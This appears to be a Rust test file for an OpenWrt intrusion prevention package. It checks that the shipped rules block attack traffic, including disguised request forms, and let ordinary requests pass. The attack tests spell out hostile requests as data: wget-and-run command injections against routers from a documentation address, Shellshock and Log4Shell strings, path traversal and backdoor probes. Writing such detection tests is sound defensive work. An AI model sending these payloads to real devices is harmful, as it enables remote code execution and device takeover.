//! The rules that the package installs: all of them can be used, find attacks written for this test, and leave
//! ordinary requests alone.
use karamazov_ips::engine::{Engine, Settings, Verdict};
use karamazov_ips::packet::{ACK, SYN};
use karamazov_ips::rules::{Loaded, Net};

const RULES: &str = include_str!("../../../../openwrt/karamazov-ips/files/ips.rules");
const OUTSIDE: [u8; 4] = [203, 0, 113, 5];
const INSIDE: [u8; 4] = [192, 168, 1, 10];

fn engine() -> Engine {
    let mut loaded = Loaded::default();
    loaded.add(RULES, 1000);
    assert!(loaded.left_out.is_empty(), "{:?}", loaded.left_out);
    assert!(loaded.rules.len() > 100);
    let settings = Settings {
        prevent: true,
        home: vec![Net::parse("192.168.0.0/16").unwrap()],
        max_flows: 4096,
        max_held: 4 << 20,
        spared: Vec::new(),
    };
    Engine::new(loaded.rules, settings)
}

fn packet(proto: u8, from: ([u8; 4], u16), to: ([u8; 4], u16), rest: &[u8], data: &[u8]) -> Vec<u8> {
    let size = (20 + 4 + rest.len() + data.len()) as u16;
    let mut p = vec![0x45, 0];
    p.extend(size.to_be_bytes());
    p.extend([0, 0, 0, 0, 64, proto, 0, 0]);
    p.extend(from.0);
    p.extend(to.0);
    p.extend(from.1.to_be_bytes());
    p.extend(to.1.to_be_bytes());
    p.extend(rest);
    p.extend(data);
    p
}

struct Lab {
    engine: Engine,
    port: u16,
    now: u64,
}

impl Lab {
    /// One connection in pieces of 1000 bytes. Says whether it was cut, and how many alerts there were.
    fn tcp(&mut self, client: [u8; 4], server: ([u8; 4], u16), data: &[u8]) -> (bool, usize) {
        self.port += 1;
        let client = (client, self.port);
        let head = |seq: u32, ack: u32, flags: u8| {
            let mut h = seq.to_be_bytes().to_vec();
            h.extend(ack.to_be_bytes());
            h.extend([0x50, flags, 4, 0, 0, 0, 0, 0]);
            h
        };
        let mut alerts = Vec::new();
        self.now += 100;
        let answer = packet(6, server, client, &head(5000, 1001, SYN | ACK), b"");
        self.engine.packet(&answer, true, self.now, &mut alerts);
        let mut cut = false;
        for (i, piece) in data.chunks(1000).enumerate() {
            let p = packet(6, client, server, &head(1001 + 1000 * i as u32, 5001, ACK), piece);
            cut |= self.engine.packet(&p, false, self.now, &mut alerts) != Verdict::Pass;
        }
        (cut, alerts.len())
    }

    fn udp(&mut self, port: u16, data: &[u8]) -> bool {
        self.port += 1;
        let size = (8 + data.len()) as u16;
        let mut rest = size.to_be_bytes().to_vec();
        rest.extend([0, 0]);
        let p = packet(17, (OUTSIDE, self.port), (INSIDE, port), &rest, data);
        self.engine.packet(&p, false, self.now, &mut Vec::new()) != Verdict::Pass
    }
}

fn lab() -> Lab {
    Lab {
        engine: engine(),
        port: 20_000,
        now: 1,
    }
}

fn get(address: &str, header: &str) -> Vec<u8> {
    format!("GET {address} HTTP/1.1\r\nHost: device.example\r\n{header}\r\n").into_bytes()
}

fn post(address: &str, kind: &str, body: &str) -> Vec<u8> {
    let size = body.len();
    format!("POST {address} HTTP/1.1\r\nHost: device.example\r\nContent-Type: {kind}\r\nContent-Length: {size}\r\n\r\n{body}")
        .into_bytes()
}

const FORM: &str = "application/x-www-form-urlencoded";

#[test]
fn attacks_are_cut_off() {
    let web = [
        get("/cgi-bin/;cd+/tmp;wget+http://198.51.100.9/a.sh;sh+a.sh", ""),
        get(
            "/shell?cd+/tmp;rm+-rf+*;wget+http://198.51.100.9/jaws;sh+/tmp/jaws",
            "",
        ),
        get("/", "User-Agent: () { :; }; /bin/bash -c 'id'\r\n"),
        get("/", "User-Agent: ${jndi:ldap://198.51.100.9/a}\r\n"),
        get("/", "X-Api-Version: ${${lower:j}ndi:ldap://198.51.100.9/a}\r\n"),
        get("/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh", ""),
        get("/vpn/../vpns/cfg/smb.conf", ""),
        post(
            "/GponForm/diag_Form?images/",
            FORM,
            "XWebPageName=diag&dest_host=`busybox+wget+http://198.51.100.9/g`&ipv=0",
        ),
        post(
            "/boaform/admin/formPing",
            FORM,
            "target_addr=%3bwget+http%3a%2f%2f198.51.100.9%2fb+-O+-%7csh&waninf=1",
        ),
        post(
            "/set.cgi",
            "application/json",
            r#"{"ntp":"a;wget http://198.51.100.9/x -O /tmp/x;sh /tmp/x"}"#,
        ),
    ];
    let mut lab = lab();
    for request in &web {
        let text = String::from_utf8_lossy(request);
        assert!(lab.tcp(OUTSIDE, (INSIDE, 80), request).0, "not found: {text}");
    }
    assert!(lab.udp(53413, b"AAAAAAAAnetcore\0"));
    assert!(lab.udp(9999, b"\x0c\x15\x33\x00aaaa"));
    assert!(lab.tcp(OUTSIDE, (INSIDE, 6667), b"AB;id\n").0);
    assert!(
        lab.tcp(OUTSIDE, (INSIDE, 8021), b"auth ClueCon\n\napi system id\n\n")
            .0
    );
}

#[test]
fn ordinary_requests_pass_without_an_alert() {
    let long_text =
        "How to install it: open a terminal, run wget https://example.org/tool.tar.gz; then tar xf \
                     tool.tar.gz && ./configure | tee log. ";
    let web = [
        get("/", ""),
        get("/search?q=how+to+use+wget+and+curl%3B+examples&lang=en", ""),
        get("/a;jsessionid=1A2B?next=/b&x=1", "Cookie: a=1; b=2; c={x}\r\n"),
        get("/cgi-bin/luci/admin/status?_=17", "User-Agent: Wget/1.21\r\n"),
        get("/files/../index.html", ""),
        post("/login.cgi", FORM, "user=admin&password=a%3Bb%7Cc%26d%60e&go=1"),
        post(
            "/comment",
            FORM,
            &format!(
                "title=Notes&text={}",
                long_text.replace(' ', "+").replace('&', "%26")
            ),
        ),
        post(
            "/comment",
            "application/json",
            &format!("{{\"text\":\"{long_text}\"}}"),
        ),
        post("/boaform/admin/formPing", FORM, "target_addr=192.0.2.1&waninf=1"),
        post(
            "/HNAP1/",
            "text/xml",
            "<soap:Envelope><GetDeviceSettings/></soap:Envelope>",
        ),
        post("/upload", "application/octet-stream", &"abc;|`$(".repeat(4000)),
    ];
    let mut lab = lab();
    for request in &web {
        let text = String::from_utf8_lossy(&request[..request.len().min(300)]).into_owned();
        assert_eq!(
            lab.tcp(OUTSIDE, (INSIDE, 80), request),
            (false, 0),
            "from outside: {text}"
        );
        assert_eq!(
            lab.tcp(INSIDE, (OUTSIDE, 80), request),
            (false, 0),
            "from inside: {text}"
        );
    }
    assert!(!lab.udp(
        53,
        b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x07example\x03org\x00\x00\x01\x00\x01"
    ));
    assert!(!lab.udp(4500, &[0u8; 120]));
    assert_eq!(
        lab.tcp(INSIDE, (OUTSIDE, 6667), b"NICK a\r\nUSER a 0 * :A\r\n"),
        (false, 0)
    );
}

/// Web servers read all of these: nginx, Node and the CGI server of Python did.
#[test]
fn an_odd_form_of_a_request_does_not_hide_the_attack() {
    let mut lab = lab();
    let mut check = |name: &str, request: &[u8]| {
        assert!(lab.tcp(OUTSIDE, (INSIDE, 80), request).0, "not found: {name}");
    };
    let line = get("/cgi-bin/;cd+/tmp;wget+http://198.51.100.9/a.sh;sh+a.sh", "");
    for blanks in [10, 4090, 5000, 9000] {
        check(
            "empty lines first",
            &[&b"\r\n".repeat(blanks / 2), &line[..]].concat(),
        );
    }
    let text = String::from_utf8(line).unwrap();
    for (from, to) in [
        ("GET /", " GET /"),
        ("GET /", "\t\r\n \x0b\x1cGET /"),
        ("GET /", "GET\x0b/"),
        ("GET /", "GET\x0c \t/"),
        ("GET /", "G3T.x /"),
        ("GET /", "X /"),
        ("GET /", "GET "),
        (" HTTP/", "\x0bHTTP/"),
    ] {
        check(
            &format!("{from} as {to:?}"),
            text.replacen(from, to, 1).as_bytes(),
        );
    }
    for size in [40, 1000] {
        check(
            "long method",
            text.replacen("GET", &"G".repeat(size), 1).as_bytes(),
        );
    }
    for size in [2, 1500, 3000, 6000] {
        let target = format!("GET {}/../", "a".repeat(size));
        check(
            &format!("no slash, address of {size}"),
            text.replacen("GET /", &target, 1).as_bytes(),
        );
    }
    for scheme in ["x", "ws", "a+b.c-d"] {
        check(
            "another scheme",
            text.replacen(" /", &format!(" {scheme}://r/"), 1).as_bytes(),
        );
    }
    let body = "target_addr=%3bwget+http%3a%2f%2f198.51.100.9%2fb+-O+-%7csh&waninf=1";
    let n = body.len();
    for lengths in [
        format!("Content-Length: {n}\r\nContent-Length: 0"),
        format!("Content-Length: 0\r\nContent-Length: {n}"),
        format!("Content-Length: {n};"),
        format!("Content-Length: {n},{n}"),
        format!("Content-Length: +{n}"),
        format!("Content-Length: {n}\r\nTransfer-Encoding: chunked"),
    ] {
        let head = format!(
            "POST /boaform/admin/formPing HTTP/1.1\r\nHost: a\r\nContent-Type: {FORM}\r\n{lengths}\r\n\r\n"
        );
        check(&lengths, format!("{head}{body}").as_bytes());
    }
    for size in [format!("{n:x}"), format!("0x{n:x}"), format!("{n:x} ;a=b")] {
        let head = format!("POST /boaform/admin/formPing HTTP/1.1\r\nHost: a\r\nContent-Type: {FORM}\r\nTransfer-Encoding: chunked\r\n\r\n");
        check(&size, format!("{head}{size}\r\n{body}\r\n0\r\n\r\n").as_bytes());
    }
}

#[test]
fn bytes_behind_a_datagram_do_not_hide_it() {
    let data = b"AAAAAAAAnetcore\0";
    let size = (8 + data.len()) as u16;
    let sum = |p: &[u8]| {
        let words = [&p[12..], &[0, 17], &size.to_be_bytes()].concat();
        let mut total: u32 = words
            .chunks(2)
            .map(|w| u32::from(w[0]) << 8 | u32::from(w[1]))
            .sum();
        while total > 0xffff {
            total = (total & 0xffff) + (total >> 16);
        }
        !(total as u16)
    };
    for behind in [0, 1, 2, 7] {
        for wrong in [0, 1] {
            let mut rest = size.to_be_bytes().to_vec();
            rest.extend([0, 0]);
            let check = sum(&packet(17, (OUTSIDE, 999), (INSIDE, 53413), &rest, data));
            rest[2..].copy_from_slice(&(check ^ wrong).to_be_bytes());
            let all = [&data[..], &[9].repeat(behind)].concat();
            let p = packet(17, (OUTSIDE, 999), (INSIDE, 53413), &rest, &all);
            assert_eq!(
                karamazov_ips::packet::intact(&p, false),
                wrong == 0,
                "{behind} bytes"
            );
            let verdict = engine().packet(&p, false, 1, &mut Vec::new());
            assert!(behind > 0 || wrong == 1 || verdict != Verdict::Pass);
        }
    }
}

#[test]
fn many_full_connections_do_not_push_out_a_half_read_request() {
    let mut engine = engine();
    let mut alerts = Vec::new();
    let mut send = |port: u16, at: u32, data: &[u8]| {
        let mut head = (1001 + at).to_be_bytes().to_vec();
        head.extend(5001u32.to_be_bytes());
        head.extend([0x50, ACK, 4, 0, 0, 0, 0, 0]);
        let p = packet(6, (OUTSIDE, port), (INSIDE, 80), &head, data);
        let verdict = engine.packet(&p, false, 10, &mut alerts);
        assert!(engine.held().0 <= 4 << 20);
        verdict
    };
    let body = "target_addr=%3bwget+http%3a%2f%2f198.51.100.9%2fb+-O+-%7csh&waninf=1";
    let request = post("/boaform/admin/formPing", FORM, body);
    let (first, last) = request.split_at(request.windows(4).position(|w| w == b"%3bw").unwrap() + 1);
    assert_eq!(send(1, 0, first), Verdict::Pass);
    for port in 2..400 {
        send(port, 0, b"POST / HTTP/1.1\r\n");
        for i in 0..16 {
            send(port, 100 + 1400 * i, &[b'x'; 1400]);
        }
    }
    assert_ne!(send(1, first.len() as u32, last), Verdict::Pass);
}

/// Chunks of blanks made every packet look at the whole body again.
#[test]
fn chunks_of_blanks_cost_a_limited_time() {
    let mut lab = lab();
    let head = b"POST / HTTP/1.1\r\nHost: a\r\nTransfer-Encoding: chunked\r\n\r\n";
    let mut time = |chunk: &[u8]| {
        let data = [&head[..], &chunk.repeat(400_000 / chunk.len())].concat();
        let start = std::time::Instant::now();
        lab.tcp(OUTSIDE, (INSIDE, 80), &data);
        start.elapsed()
    };
    let (words, blanks) = (time(b"1\na\n"), time(b"1\n \n"));
    assert!(blanks < words * 10, "{blanks:?} against {words:?}");
}

#[test]
fn many_ipv6_headers_do_not_hide_a_packet() {
    for headers in [0, 1, 8, 9, 100] {
        let mut chain = [60, 0, 1, 4, 0, 0, 0, 0].repeat(headers);
        if let Some(at) = chain.len().checked_sub(8) {
            chain[at] = 17;
        }
        let data = b"AAAAAAAAnetcore\0";
        chain.extend([3, 231, 0xd0, 0xa5, 0, 8 + data.len() as u8, 0, 0]);
        chain.extend(data);
        let mut p = vec![0x60, 0, 0, 0];
        p.extend((chain.len() as u16).to_be_bytes());
        p.extend([if headers > 0 { 60 } else { 17 }, 64]);
        p.extend([7; 32]);
        p.extend(chain);
        let found = karamazov_ips::packet::parse(&p).unwrap();
        assert_eq!((found.dst.port, found.payload), (53413, &data[..]), "{headers}");
    }
}
